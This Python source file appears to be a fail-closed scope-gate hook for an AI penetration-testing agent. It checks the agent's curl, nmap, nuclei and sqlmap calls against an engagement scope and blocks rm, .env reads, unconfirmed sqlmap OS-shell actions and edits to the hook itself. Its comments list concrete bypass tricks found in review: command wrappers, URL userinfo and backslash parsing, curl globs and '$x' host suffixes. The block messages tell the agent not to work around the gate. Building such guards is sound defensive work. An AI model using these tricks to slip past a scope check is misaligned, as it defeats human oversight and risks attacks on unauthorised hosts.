                # targets, never a host to scope-check.
                if i + 1 < len(args):
                    i += 1
            else:
                for f in flags:
                    if w.startswith(f + "="):
                        value = w[len(f) + 1:]
                        break
            if value is not None:
                hosts.extend(_bare_host_candidates(value))
            i += 1
    elif tool == "dalfox":
        # dalfox's single-target modes are `dalfox url <target>` and
        # `dalfox sxss <target>` -- the token after the subcommand is the
        # destination (a scheme URL is also handled by URL_RE). `dalfox file
        # <list>`/`pipe` read a file/stdin, so they carry no inline host.
        for i, w in enumerate(args):
            if w in ("url", "sxss") and i + 1 < len(args):
                hosts.extend(_bare_host_candidates(args[i + 1]))
    elif tool in _POSITIONAL_HOST_TOOLS:
        skip_next = False
        for w in args:
            if skip_next:
                skip_next = False
                continue
            if w in _NMAP_SKIP_VALUE_FLAGS:
                # A value-flag's following token is a file/port/script, not a
                # host -- skip it so a dotted value isn't mistaken for a
                # second target. Attached forms (`-p80`, `--script=...`) are
                # a single token starting with `-`, handled by the flag skip
                # below, so no value token follows to skip.
                skip_next = True
                continue
            if w.startswith("-"):
                continue
            hosts.extend(_bare_host_candidates(w))
    elif tool in _CURL_LIKE_TOOLS:
        out = _wget_output_target(args) if tool == "wget" else _curl_output_target(args)
        data_flags = _WGET_DATA_FLAGS if tool == "wget" else (_CURL_DATA_FLAGS | _CURL_FILE_FLAGS)
        skip_next = False
        for w in args:
            if skip_next:
                skip_next = False
                continue
            if w in data_flags:
                skip_next = True
                continue
            if w.startswith("-") or (out is not None and w == out):
                continue
            hosts.extend(_bare_host_candidates(w))
    return hosts


def _bare_hosts_from_tier2_args(text: str) -> list[str]:
    """Position-aware schemeless-host extraction (issue #129). Splits `text`
    into shell sub-commands (same _CHAIN_SPLIT_RE used by the rm/.env/
    protected-path checks) and, for each sub-command that actually invokes a
    Tier-2 binary, extracts hosts only from that tool's own network-
    destination arguments -- never from arbitrary tokens elsewhere in the
    command. The tool is located by basename ANYWHERE in the piece (not just
    first word), so a leading wrapper (`timeout 30 curl ...`) or shell keyword
    (`do curl ...` inside a loop body) doesn't hide it."""
    hosts: list[str] = []
    for piece in _CHAIN_SPLIT_RE.split(text):
        try:
            words = shlex.split(piece)
        except ValueError:
            words = piece.split()
        idx = next(
            (i for i, w in enumerate(words) if w.rsplit("/", 1)[-1] in TIER2_BASH_TOOLS),
            None,
        )
        if idx is None:
            continue
        tool = words[idx].rsplit("/", 1)[-1]
        hosts.extend(_hosts_from_tier2_tool_args(tool, words[idx + 1:]))
    return hosts


# Commands that only print/filter text: a URL in their arguments is never
# contacted -- unless their output is piped into another command (which may
# fetch it: `echo URL | xargs curl`, `echo URL | curl -K -`).
_SAFE_TEXT_COMMANDS = frozenset({
    "echo", "printf", "grep", "egrep", "fgrep", "rg", "cat", "jq", "head", "tail",
    "sort", "uniq", "wc", "cut", "tr", "column", "nl", "less", "more", "tee",
    "diff", "comm", "true", "false", "ls", "stat", "file",
})
_HEADER_FLAGS = frozenset({"-H", "--header", "--proxy-header"})
# per tool: options with which it reads its targets/URLs from a file or config
_TARGET_FILE_FLAGS = {
    "curl": frozenset({"-K", "--config"}),
    "curl-rl.sh": frozenset({"-K", "--config"}),
    "wget": frozenset({"-i", "--input-file"}),
    "nuclei": frozenset({"-l", "-list"}),
    "httpx": frozenset({"-l", "-list"}),
    "katana": frozenset({"-list"}),
    "nmap": frozenset({"-iL"}),
    "subfinder": frozenset({"-dL", "-list"}),
    "sqlmap": frozenset({"-m", "-r", "-l"}),
    "dalfox": frozenset({"file", "pipe"}),
    "ffuf": frozenset({"-request"}),
    "xargs": frozenset({"-a", "--arg-file"}),
}
# nuclei flags whose value is a TEMPLATE location, not a target
_NUCLEI_TEMPLATE_FLAGS = frozenset({
    "-t", "-templates", "-w", "-workflows", "-tu", "-template-url", "-wu", "-workflow-url",
})


def _url_host(text: str) -> str:
    m = URL_RE.search(text)
    if not m:
        return ""
    try:
        return urlsplit(m.group(0)).hostname or ""
    except ValueError:
        return ""


def _filter_fetch_args(tool: str, args: list[str]) -> list[str]:
    """curl/wget arguments with the VALUES of data/header/file options blanked
    (request data is sent, not contacted). A `Host:` header value is kept: it
    routes the request to that vhost."""
    value_flags = (_CURL_DATA_FLAGS | _CURL_FILE_FLAGS) if tool != "wget" else _WGET_DATA_FLAGS
    # `--variable u=URL` + `--expand-url '{{u}}'` CONTACTS the variable's value
    value_flags = value_flags - {"--variable"}
    out, pending = [], None
    for w in args:
        if pending is not None:
            keep = pending == "header" and bool(_HOST_HEADER_NAME_RE.match(w))
            out.append(w if keep else "")
            pending = None
            continue
        if w in _HEADER_FLAGS:
            out.append(w)
            pending = "header"
        elif w in value_flags:
            out.append(w)
            pending = "data"
        elif w.startswith("--") and "=" in w and w.split("=", 1)[0] in (value_flags | _HEADER_FLAGS):
            name, value = w.split("=", 1)
            keep = name in _HEADER_FLAGS and bool(_HOST_HEADER_NAME_RE.match(value))
            out.append(w if keep else name + "=")
        elif (not w.startswith("--") and len(w) > 2 and w[:2] in value_flags
              and tool != "wget"):
            out.append(w[:2])  # attached short value: -dDATA, -HHeader (curl)
        else:
            out.append(w)
    return out


def _contacted_text(command: str) -> str | None:
    """The command rewritten to only what can make a Tier-2 tool CONTACT a host
    (2026-12-04, user decision: an in-scope command must not be blocked by a
    URL that is only data): plain text commands (echo/grep/cat/...) whose output
    is not piped onward are dropped, curl/wget data/header/file option values
    are blanked, nuclei template URLs on dev-infra hosts are blanked, and
    redirect targets (`> notes.md`) are gone (the tokenizer drops them).
    Everything else -- every other command, every other argument -- is kept and
    scope-checked as before. Returns None (caller keeps the old whole-command
    scan) when the command has a substitution (`$(...)`, backticks, `<(...)`)
    or cannot be tokenized reliably. A heredoc whose body is only text written
    to a file is removed first (#219, see _strip_inert_heredocs); any other
    heredoc still returns None."""
    if "<<" in command:
        stripped = _strip_inert_heredocs(command)
        if stripped is None:
            return None
        command = stripped
    if "`" in command or "$(" in command or "<(" in command or ">(" in command:
        return None
    tokens = _shell_tokens(command)
    if tokens is None:
        return None
    groups: list[tuple[list[str], str]] = []
    words: list[str] = []
    skip_target = False
    for text, is_op in tokens + [(";", True)]:
        if is_op and text == "REDIR":
            skip_target = True  # `> notes.md`: a local file, never contacted
        elif is_op:
            groups.append((words, text))
            words, skip_target = [], False
        elif skip_target:
            skip_target = False
        else:
            words.append(text)
    parts: list[str] = []
    for ws, op in groups:
        stripped = _strip_plant_wrappers(list(ws))
        head = stripped[0].rsplit("/", 1)[-1] if stripped else ""
        # A tool reading its targets from a FILE/config (`curl -K f`, `wget -i f`,
        # `nuclei -l f`) may be fed by an earlier `echo URL > f` in the same
        # command: keep the old whole-command scan then (code review).
        file_flags = _TARGET_FILE_FLAGS.get(head, frozenset())
        if any(w in file_flags or w.split("=", 1)[0] in file_flags for w in stripped[1:]):
            return None
        kept = ws
        if head in _SAFE_TEXT_COMMANDS and op not in ("|", "|&"):
            kept = []
        elif head in _CURL_LIKE_TOOLS:
            i = len(ws) - len(stripped)
            kept = ws[:i + 1] + _filter_fetch_args(head, ws[i + 1:])
        elif head == "nuclei":
            kept, skip = [], False
            for w in ws:
                if skip:
                    # a comma-separated list is blanked only if EVERY entry is a
                    # dev-infra URL (security review)
                    entries = [e for e in w.split(",") if e]
                    all_dev = bool(entries) and all(_is_dev_infra_host(_url_host(e)) for e in entries)
                    kept.append("" if all_dev else w)
                    skip = False
                    continue
                kept.append(w)
                skip = w in _NUCLEI_TEMPLATE_FLAGS
        if kept:
            parts.append(" ".join(shlex.quote(w) for w in kept))
        parts.append(op if op != "\n" else ";")
    return " ".join(parts)


def _extract_hosts_from_bash(command: str) -> list[str]:
    # Regression (S-GATE adversarial-regression finding, CONFIRMED, 4
    # independent verification passes, 9/10 confidence each): a bare
    # `_first_word(command) not in TIER2_BASH_TOOLS` check only recognized
    # the invoked binary when it was the LITERAL first token of the whole
    # command -- unlike _is_rm_command()/_reads_env_file()/
    # _is_persistent_rce_command()/_writes_protected_path(), which already
    # handle a leading wrapper or a chained sub-command. `env curl ...`,
    # `timeout 30 curl ...`, `nice curl ...`, and `echo hi && curl ...`
    # (all live-reproduced) made this return [] -- skipping the
    # out-of-scope-target check entirely, silently, with no audit log
    # entry, for a call that would be BLOCKED as a bare `curl ...`.
    # Scanning every word's basename (the same fix already applied to
    # _is_persistent_rce_command() for the identical bug class) rather
    # than relying on positional first-word matching closes this
    # regardless of what wrapper/chaining precedes the real binary.
    if not (_bash_basenames(command) & TIER2_BASH_TOOLS):
        return []

    # Blank out -H/--header flag values before any URL/hostname extraction
    # runs, so a header VALUE (data being sent) is never mistaken for the
    # request's actual destination (data being sent TO) -- see
    # HEADER_VALUE_RE's own comment for the full rationale. Two cases are
    # exempted from blanking (left exposed to normal extraction below) by
    # _blank_header_value_unless_exempt(): a command substitution embedded
    # in the value, and a literal Host header's value.
    #
    # 2026-12-04: when the command tokenizes cleanly, only the parts that can
    # make a tool contact a host are scanned (see _contacted_text); otherwise
    # the whole command is scanned exactly as before.
    contacted = _contacted_text(command)
    working = HEADER_VALUE_RE.sub(_blank_header_value_unless_exempt,
                                  contacted if contacted is not None else command)

    # Prefer real URL parsing over blanket regex where a scheme is present --
    # this is what actually distinguishes "the host curl is contacting" from
    # a same-looking substring in the URL's own path (curl .../main/file.txt
    # regex-matches "file.txt" as if it were a second hostname otherwise).
    hosts: list[str] = []
    seen_spans: list[tuple[int, int]] = []
    for m in URL_RE.finditer(working):
        try:
            host = urlsplit(m.group(0)).hostname
        except ValueError:
            # A `[` that is not a valid IPv6 literal used to raise here and
            # block the whole command as an "internal error" -- including a
            # plain JS-mining pipeline like `curl ... | grep -oE
            # 'https://[^"]+'`. Two very different things land here:
            #  * a regex (grep/sed pattern): its host part has one of `^ * +
            #    ( )`, which curl's own hostname check rejects and no `[x-y]`
            #    range can produce -- but NOT if it also has `{`/`}`: a curl
            #    `{^,}` set can drop the bad character again
            #    (`evil-cor[p-p].com{^,}` -> evil-corp.com);
            #  * a curl URL GLOB (`evil-cor[p-p].com`, `[1-1]69.254.169.254`):
            #    curl expands it and really connects, so it must still fail
            #    closed. Its raw host text is kept as the candidate; it then
            #    only passes if an in_scope pattern matches it literally
            #    (`[a-z].target.com` vs `*.target.com`), else it is blocked.
            # Position-independent on purpose, like every URL_RE match: the
            # piece split below can cut inside quotes, so "only check it when
            # it is a curl argument" would be bypassable.
            authority = re.split(r"[/?#]", m.group(0).split("://", 1)[1], maxsplit=1)[0]
            host_text = authority.rsplit("@", 1)[-1].split("$", 1)[0]
            if "[" not in host_text and "]" not in host_text:
                # Not the bracket case (e.g. an NFKC-normalising fullwidth
                # `／`): re-raise so main()'s fail-closed net blocks it exactly
                # as before. Appending the raw URL is NOT enough -- a URL
                # ending in `.json` is exempted as a "filename" (code review).
                raise
            # Security-review findings: (a) an IPv6 zone id (`[addr%*%]`) is
            # accepted by curl with any text, so check the address itself;
            # (b) literal text BEFORE the bracket (`evil[a-a].com*`,
            # `16[9-9]...*`) means shell/curl globbing can still yield a real
            # host -- only a host text that STARTS with `[` and has no `%`
            # zone (a grep/sed class like `[^"]+`) is skipped as a regex.
            if host_text.startswith("["):
                inner = host_text[1:].split("]", 1)[0].split("%", 1)[0]
                try:
                    hosts.append(str(ipaddress.ip_address(inner)))
                except ValueError:
                    pass
            looks_like_regex = (host_text.startswith("[") and "%" not in host_text
                                and re.search(r"[\^*+()]", host_text)
                                and not re.search(r"[{}]", host_text))
            if not looks_like_regex:
                hosts.append(host_text)
            continue
        seen_spans.append(m.span())
        if host:
            hosts.append(host)

    # Remove matched URL spans before the fallback bare-hostname scan, so a
    # URL's own path/query never gets double-scanned by HOSTNAME_RE.
    remainder = working
    for start, end in sorted(seen_spans, reverse=True):
        remainder = remainder[:start] + " " + remainder[end:]

    # Email-shaped spans are NO LONGER blanked here (2026-11-22). Blanking them
    # was a pre-#129 fix for emails inside request DATA, but it also erased a
    # real destination written as `user@host` (`curl admin@evilcorp.com/x`,
    # `nuclei -u user@evilcorp.com` -- curl/wget/Go read that as userinfo +
    # host), so it was never scope-checked. The position-aware scan below only
    # reads destination arguments, and for curl/wget it now skips the values
    # of data-carrying flags (_CURL_DATA_FLAGS), which is where request-body
    # emails actually live.

    # Issue #129: position-aware schemeless-host extraction replaces the old
    # `HOSTNAME_RE.findall(remainder)` whole-command scan, which treated any
    # word.word token (json.load, sys.path.insert, login.php, A.jar, a $var
    # string) as a host candidate and recurred as a false-positive scope
    # block across engagements. A schemeless host is now pulled only from a
    # real network-destination argument of the Tier-2 tool actually being
    # invoked (see _bare_hosts_from_tier2_args). Full scheme URLs are already
    # captured above by URL_RE. Each extracted host is then normalized to the
    # literal label a shell actually contacts: an unresolved `$`-variable suffix
    # is stripped (`evilcorp.com$x` -> `evilcorp.com`, a scheme URL's host
    # portion included) rather than dropping the whole host, so an out-of-scope
    # host can't be smuggled past the gate as `curl https://evilcorp.com$x/`; a
    # host that is purely a variable (`$HOST`) strips to "" and is skipped.
    hosts.extend(_bare_hosts_from_tier2_args(remainder))
    # Dev-infra hosts are exempt only when every Tier-2 binary in the whole
    # command is a plain fetcher: `curl -sL https://raw.githubusercontent.com/...`
    # passes, but `curl ... && nuclei -u https://github.com/` does not.
    # judged on the contacted text when available: a tool name that only appears
    # in an echo (`echo 'running nuclei'`) does not cancel the download exemption
    download_only = (_bash_basenames(contacted if contacted is not None else command)
                     & TIER2_BASH_TOOLS) <= _CURL_LIKE_TOOLS
    normalized: list[str] = []
    for h in hosts:
        literal = h.split("$", 1)[0]
        if literal and not _is_candidate_exempt(literal, download_only=download_only):
            normalized.append(literal)
    return normalized


def _host_candidate_of(text: str) -> str:
    """IP literal of `text`'s host part, else its first HOSTNAME_RE match,
    else `text` raw (an unrecognised value then fails closed downstream)."""
    ip = _ip_literal(_host_part(text))
    if ip:
        return ip
    found = HOSTNAME_RE.findall(text)
    return found[0] if found else text


def _tool_input_candidates(piece: str) -> list[str]:
    """Hosts a Tier-2 MCP arg value may make the tool contact. Always includes
    the original candidate (first HOSTNAME_RE match of the raw value), and
    for a URL-shaped value (a scheme or `user@host`) ALSO the host a URL
    parser finds -- so `http://example.com@evilcorp.com/` checks evilcorp.com
    (2026-11-22; the first match alone, example.com, is exempt and hid it).
    Both are kept because parsers disagree: `\\` is a path delimiter for
    Chromium (WHATWG) but not for Python's urlsplit, so for
    `http://evilcorp.com\\@127.0.0.1/` urlsplit says 127.0.0.1 while the
    browser loads evilcorp.com. `\\` is normalised to `/` first as well."""
    found = HOSTNAME_RE.findall(piece)
    out = [found[0]] if found else []
    if "://" in piece or "@" in piece:
        # Parse it both ways -- raw (curl/urllib3: `\` is a userinfo char, so
        # `http://127.0.0.1\@8.8.8.8/` contacts 8.8.8.8) and with `\` as `/`
        # (Chromium) -- and check every host either reading yields. A value
        # that won't parse is kept raw so it fails closed, as before.
        for variant in dict.fromkeys((piece, piece.replace("\\", "/"))):
            try:
                # A protocol-relative `//host` value already starts with its
                # authority; prepending another `//` would make it empty.
                rel = variant if variant.startswith("//") else "//" + variant
                parsed = urlsplit(variant if "://" in variant else rel).hostname
            except ValueError:
                out.append(piece)
                continue
            if parsed:
                out.append(_host_candidate_of(parsed))
    else:
        ip = _ip_literal(_host_part(piece))
        if ip:
            out.append(ip)
    # Nothing name- or IP-shaped: keep the raw value (old behaviour), which
    # then fails closed in is_in_scope unless it really matches.
    return list(dict.fromkeys(out)) or [piece]


def _extract_hosts_from_tool_input(tool_input: dict) -> list[str]:
    hosts: list[str] = []
    for key in HOST_ARG_KEYS:
        val = tool_input.get(key)
        if not isinstance(val, str):
            continue
        pieces = re.split(r"[,\s]+", val)
        # Chromium (WHATWG) deletes tab/CR/LF anywhere inside a URL, so a
        # browser tool given `//127.0.0.1<TAB>example.com/` loads
        # 127.0.0.1example.com -- while the split above sees two exempt
        # pieces. For URL-shaped values, ALSO check the browser's reading.
        # (Not for plain host lists: `a.com\nb.com` must not become a.comb.com.)
        if re.search(r"[\t\r\n]", val) and ("://" in val or val.lstrip().startswith("//")):
            pieces += re.split(r"[, ]+", re.sub(r"[\t\r\n]", "", val))
        for piece in pieces:
            piece = piece.strip()
            if not piece:
                continue
            for candidate in _tool_input_candidates(piece):
                if not _is_candidate_exempt(candidate) and candidate not in hosts:
                    hosts.append(candidate)
    return hosts


def _mcp_server_name(tool_name: str) -> str:
    # Claude Code MCP tool names are "mcp__<server>__<tool>"
    parts = tool_name.split("__")
    return parts[1] if len(parts) >= 2 else ""


def _mcp_tool_name(tool_name: str) -> str:
    # "mcp__<server>__<tool>" -- the tool part may itself contain "__".
    parts = tool_name.split("__")
    return "__".join(parts[2:]) if len(parts) >= 3 else ""



def _block(msg: str) -> int:
    print(msg, file=sys.stderr)
    return 2


def main() -> int:
    # S1 (fail-closed target-touching scope behavior): malformed stdin means
    # this hook cannot even determine which tool call it's guarding -- it
    # might be a raw Tier-2 curl/nuclei/etc. call to an out-of-scope host,
    # which is exactly what this hook exists to catch. Previously returned 0
    # here ("fail open, never break the session over this"); that let a
    # corrupted/tampered hook invocation silently allow the one class of
    # call this hook is the sole enforcement point for. Block instead --
    # this stops only the ONE gated tool call that produced the malformed
    # payload (exit 2, clear stderr reason), not the session itself. In real
    # operation Claude Code constructs this JSON itself from the tool call
    # already in flight, so this is not expected to fire on ordinary
    # Read/Edit/git-status traffic.
    try:
        payload = json.load(sys.stdin)
    except (json.JSONDecodeError, ValueError):
        return _block(
            "BLOCKED by scope gate: could not parse the hook's own stdin "
            "payload (malformed JSON). Failing closed rather than silently "
            "allowing a tool call this hook could not inspect -- retry the "
            "tool call; if this persists, the hook invocation itself is "
            "broken and needs a human look."
        )

    # Syntactically valid JSON that isn't shaped like {"tool_name": ...,
    # "tool_input": {...}} (a bare null/list/string/number, or a dict whose
    # tool_name isn't a string) leaves this hook just as unable to identify
    # the tool call as the parse-failure case above -- same reasoning, same
    # fail-closed response. Found live during review: e.g. `echo null |
    # ...` previously crashed on payload.get() with an uncaught
    # AttributeError (exit 1), which the real caller (.claude/settings.json's
    # PreToolUse dispatch, which treats a non-2 exit as an implicit allow)
    # would let through -- the exact fail-open gap S1 exists to close, just
    # reachable one step earlier than the Tier-2 evaluation below.
    if not isinstance(payload, dict):
        return _block(
            "BLOCKED by scope gate: hook payload is not a JSON object. "
            "Failing closed rather than silently allowing a tool call this "
            "hook could not inspect."
        )

    tool_name = payload.get("tool_name", "")
    if not isinstance(tool_name, str):
        return _block(
            "BLOCKED by scope gate: hook payload's tool_name is not a "
            "string. Failing closed rather than silently allowing a tool "
            "call this hook could not inspect."
        )

    # Decided purely from tool_name, before tool_input is ever touched --
    # this is what keeps the fail-closed shape-checks below from widening
    # the gate to non-Tier2 tools. A malformed/unexpected tool_input on a
    # tool this hook was never going to gate (Read, Grep, WebFetch, ...)
    # must still pass straight through untouched.
    #
    # S6 (hook tamper-resistance) widens this narrowing to also let
    # Edit/Write/NotebookEdit through -- previously EVERY tool call other
    # than Bash/mcp__ returned 0 here immediately, meaning this hook never
    # evaluated an Edit/Write/NotebookEdit call at all, regardless of what
    # file it targeted. Read/Grep/WebFetch/etc. are still exempt.
    if (
        tool_name != "Bash"
        and not tool_name.startswith("mcp__")
        and tool_name not in _EDIT_FILE_PATH_KEYS
    ):
        return 0

    global _PAYLOAD_CWD
    _cwd = payload.get("cwd")
    _PAYLOAD_CWD = _cwd if isinstance(_cwd, str) and os.path.isabs(_cwd) else None

    tool_input = payload.get("tool_input", {})
    if tool_input is None:
        tool_input = {}
    if not isinstance(tool_input, dict):
        return _block(
            f"BLOCKED by scope gate: {tool_name!r} call's tool_input is not "
            "a JSON object. Failing closed rather than silently allowing a "
            "tool call this hook could not inspect."
        )

    command = tool_input.get("command", "")
    if tool_name == "Bash" and not isinstance(command, str):
        return _block(
            "BLOCKED by scope gate: this Bash call's command is not a "
            "string. Failing closed rather than silently allowing a tool "
            "call this hook could not inspect."
        )

    # S6 (hook tamper-resistance) -- same blanket, unconditional category
    # as the rm/.env/os-shell blocks below, but the ONLY one of these that
    # evaluates non-Bash tool calls (Edit/Write/NotebookEdit) at all.
    # Covers a call that would write to scope_gate_hook.py itself or a
    # file it depends on to enforce S1-S5 (see _PROTECTED_RELATIVE_PATHS).
    # Own fail-closed try/except, same discipline as the RCE-confirm gate
    # below: an internal error here must not silently allow a tamper
    # attempt through -- that would reopen the exact S1 bug class one
    # check later, just for a different surface.
    try:
        protected_hit = None
        if tool_name in _EDIT_FILE_PATH_KEYS:
            protected_hit = _protected_path_from_edit_tool(tool_name, tool_input)
        elif tool_name == "Bash":
            protected_hit = _writes_protected_path(command)

        if protected_hit is not None:
            if hook_confirm.check_valid():
                # Confirmed-and-allowed action gets its own audit trail,
                # same reasoning as the RCE-confirm gate below: a protected-
                # path write has no other audit_log wiring anywhere in this
                # file.
                _log_call(
                    "hook-tamper-resistance-confirmed",
                    [tool_name, str(protected_hit)],
                    returncode=None, duration_ms=0.0, block=None,
                )
            else:
                return _block(
                    "BLOCKED by hook tamper-resistance: this call would "
                    f"write to {str(protected_hit)!r}, part of the "
                    "scope-gate enforcement boundary itself (scope_gate_"
                    "hook.py or a file it depends on to enforce scope/"
                    "secrets/RCE-confirm controls). This needs an "
                    "explicit, interactive human confirm before it's "
                    "allowed -- ask the user to run "
                    "`scripts/confirm-hook-edit.sh` themselves, in their "
                    "own terminal (it refuses if not run interactively), "
                    "then retry this exact call. Valid for ~30 minutes "
                    "and covers multiple protected-path writes, not just "
                    "one."
                )
    except Exception as exc:  # noqa: BLE001 -- deliberate fail-closed net, see comment above
        return _block(
            "BLOCKED by hook tamper-resistance: internal error while "
            f"evaluating the protected-path check ({exc!r}). Failing "
            "closed rather than silently allowing a call this hook could "
            "not verify."
        )

    # Blanket rm block -- unconditional, independent of scope/engagement
    # state entirely (this is a "never run rm, never ask" rule, not a
    # target-scope rule). .claude/settings.json's `Bash(rm *)`/`Bash(rm)`
    # permissions.deny already enforces this before the call even reaches
    # this hook; this check is the defense-in-depth backstop in case that
    # permission is ever edited away or a command slips past the glob.
    if tool_name == "Bash" and _is_rm_command(command):
        return _block(
            "BLOCKED: rm is disabled by default in this repo -- ask the user "
            "to delete the file themselves, or move it aside instead of "
            "removing it."
        )

    # S3 (secrets scoped out of untrusted execution) -- same blanket,
    # unconditional category as the rm-block above. See _reads_env_file()'s
    # own comment for what this does and doesn't catch.
    if tool_name == "Bash" and _reads_env_file(command):
        return _block(
            "BLOCKED: reading .env directly is disabled by default in this "
            "repo -- every real credential consumer reads it via "
            "dotenv_loader.get_secret() inside a trusted MCP server "
            "process, never via a shell command. If you need to verify a "
            "key is set, ask the user, or check via an MCP tool that "
            "already reads it server-side."
        )

    # S4 (persistent-RCE / state-changing confirmation tier) -- same
    # blanket, unconditional category as the rm-block and .env-block
    # above (fires regardless of whether a host was extractable from the
    # command text, so a `sqlmap -r request.txt --os-shell` invocation
    # with no literal host in the command is still gated). See
    # _is_persistent_rce_command()'s own comment for what this matches and
    # rce_confirm.py for how the human-confirm/target-binding side works.
    #
    # Needs the active engagement's target to bind the confirmation token
    # to (see rce_confirm.check_and_consume()) and does real file I/O
    # (rce_confirm.check_and_consume() itself) -- wrapped in its own
    # fail-closed try/except, same discipline as the Tier-2 net below.
    # Regression (code-review finding, CONFIRMED): this used to sit
    # unguarded outside any try/except -- an internal error here (a
    # permissions/disk error reading the token) would propagate uncaught
    # out of main(), and since only exit 2 is this harness's documented
    # block signal, both real callers would treat that as an implicit
    # ALLOW, letting a persistent-RCE command through on an internal
    # error -- exactly the fail-open class S1 exists to close, reopened
    # one check later in the same function.
    if tool_name == "Bash" and _is_persistent_rce_command(command):
        try:
            try:
                rce_engagement = load_engagement()
            except (NoEngagementFile, RuntimeError):
                return _block(
                    "BLOCKED by scope gate: no engagement.yaml found, but "
                    "this command requests a persistent OS-shell / "
                    "state-changing sqlmap action. Write engagement.yaml "
                    "first, then get explicit human confirmation via "
                    "scripts/confirm-os-shell.sh."
                )
            if not rce_confirm.check_and_consume(rce_engagement.target):
                return _block(
                    "BLOCKED: this sqlmap call requests a persistent "
                    "OS-shell / state-changing action (--os-shell/"
                    "--os-pwn/--os-cmd/--os-bof) against "
                    f"{rce_engagement.target!r}. This needs an explicit, "
                    "interactive human confirm before it runs -- being "
                    "in-scope is not enough on its own. Ask the user to "
                    f"run `scripts/confirm-os-shell.sh {rce_engagement.target}` "
                    "themselves, in their own terminal (it refuses if not "
                    "run interactively), then retry this exact command."
                )
        except Exception as exc:  # noqa: BLE001 -- deliberate fail-closed net, see comment above
            return _block(
                "BLOCKED by scope gate: internal error while evaluating "
                f"the persistent-RCE confirmation gate ({exc!r}). Failing "
                "closed rather than silently allowing a call this hook "
                "could not verify."
            )
        # Confirmed and allowed -- the one action this whole gate exists
        # for must leave an audit trail. Unlike curl/wget below, a raw
        # Bash sqlmap call has no OTHER audit_log wiring anywhere in this
        # file (sqlmap is normally assumed to be audited via sqlmap-mcp's
        # own run_tool(), which a raw Bash call never goes through).
        try:
            rce_args = shlex.split(command)[1:]
        except ValueError:
            rce_args = []
        _log_call("sqlmap-os-shell-confirmed", rce_args, returncode=None, duration_ms=0.0, block=None)

    # S1 (fail-closed target-touching scope behavior): everything in this
    # try -- binary/server narrowing, host extraction from tool_input,
    # engagement load, in-scope check -- is the Tier-2 (target-touching)
    # evaluation this hook exists to perform. A `return 0` for a tool this
    # hook has determined is NOT Tier-2 (non-Tier-2 MCP server, a
    # locally-scoped tool on a mixed server) is an ordinary, intentional
    # exit from inside the try -- returning doesn't raise, so it never
    # reaches the except below, and this does NOT widen the gate to
    # non-Tier2 tools. What the except DOES catch is any unexpected
    # exception raised while evaluating a call already identified as
    # Tier-2 (a malformed engagement.yaml, a bug in host extraction, etc.)
    # -- previously such an exception propagated uncaught, and since only
    # exit 2 is this harness's documented block signal, that silently
    # allowed the call through. Block instead. load_engagement()'s own two
    # documented exceptions still get their own specific message via a
    # small nested try immediately around that one call (see below); this
    # outer except is the generic net for everything else.
    try:
        if tool_name == "Bash":
            candidates = _extract_hosts_from_bash(command)
        else:
            server = _mcp_server_name(tool_name)
            if server in TIER2_MCP_SERVERS:
                if _mcp_tool_name(tool_name) in TIER2_LOCAL_ONLY_TOOLS.get(server, frozenset()):
                    return 0
                candidates = _extract_hosts_from_tool_input(tool_input)
            elif server in TIER2_MCP_TOOLS:
                # Mixed server: only the named network tools are gated; every
                # other tool on it is local and passes straight through.
                if _mcp_tool_name(tool_name) not in TIER2_MCP_TOOLS[server]:
                    return 0
                candidates = _extract_hosts_from_tool_input(tool_input)
            else:
                return 0

        if not candidates:
            return 0

        # load_engagement()'s own two documented exceptions get a nested,
        # specific try/except here rather than sharing the outer except
        # below -- `candidates` is only guaranteed bound by this point (the
        # `if not candidates: return 0` above already ran), so the
        # candidates[0] reference in this message would be unsafe if
        # NoEngagementFile/RuntimeError could somehow be raised any
        # earlier. Nesting keeps that guarantee explicit instead of relying
        # on "the extraction helpers happen not to raise those two types."
        try:
            engagement = load_engagement()
        except (NoEngagementFile, RuntimeError):
            return _block(
                "BLOCKED by scope gate: no engagement.yaml found, but this call "
                f"names a real-looking target host ({candidates[0]!r}). Write "
                "engagement.yaml at Phase 0 before any Tier-2 action, or use a "
                "known test host (example.com/localhost) for MCP server dev work."
            )

        for host in candidates:
            if not is_in_scope(host, engagement):
                return _block(
                    f"BLOCKED by scope gate: {host!r} is not in engagement.yaml's "
                    f"in_scope list for {engagement.target!r}. Refusing this tool "
                    "call -- do not work around this."
                )
    except Exception as exc:  # noqa: BLE001 -- deliberate fail-closed net, see comment above
        return _block(
            "BLOCKED by scope gate: internal error while evaluating this "
            f"Tier-2 call ({exc!r}). Failing closed rather than silently "
            "allowing a call this hook could not verify -- do not work "
            "around this; fix the underlying error (e.g. a malformed "
            "engagement.yaml) instead."
        )

    # curl/wget/curl-rl.sh have no dedicated MCP wrapper (see the module
    # docstring/TIER2_BASH_TOOLS comment above), so nothing else in this
    # codebase ever routes them through tool_resolver.run_tool() -- meaning
    # nothing else ever calls audit_log.log_call() for them either. Wire it
    # in here, once scope has genuinely passed for a real in-scope host (not
    # for the other TIER2_BASH_TOOLS members -- those already get audited
    # exactly once via their own MCP server's run_tool() call, so doing it
    # here too would double-log every raw-Bash nmap/nuclei/etc. invocation
    # that's also MCP-wrapped).
    # This is a PreToolUse hook -- the command hasn't run yet, so there's no
    # real returncode/duration/WAF-block classification available the way
    # run_tool() has after the fact; logged as None/0.0/None. That still
    # captures the primary audit value (exact command + args + timestamp of
    # every real Tier-2 curl/wget/curl-rl.sh attempt) without the
    # schema-risk of correlating a second PostToolUse hook by callID.
    # Same wrapper/chain fix as _extract_hosts_from_bash() above, applied
    # here too -- this used the identical unwrapped _first_word() check, so
    # a wrapped call that now correctly reaches the scope check (fixed
    # above) was still silently skipping the audit log entry even once
    # allowed.
    if tool_name == "Bash":
        try:
            words = shlex.split(command)
        except ValueError:
            words = command.split()
        match_idx, name = next(
            ((i, w.rsplit("/", 1)[-1]) for i, w in enumerate(words)
             if w.rsplit("/", 1)[-1] in ("curl", "wget", "curl-rl.sh")),
            (None, None),
        )
        if name is not None:
            _log_call(name, words[match_idx + 1:], returncode=None, duration_ms=0.0, block=None)

    return 0


if __name__ == "__main__":
    sys.exit(main())
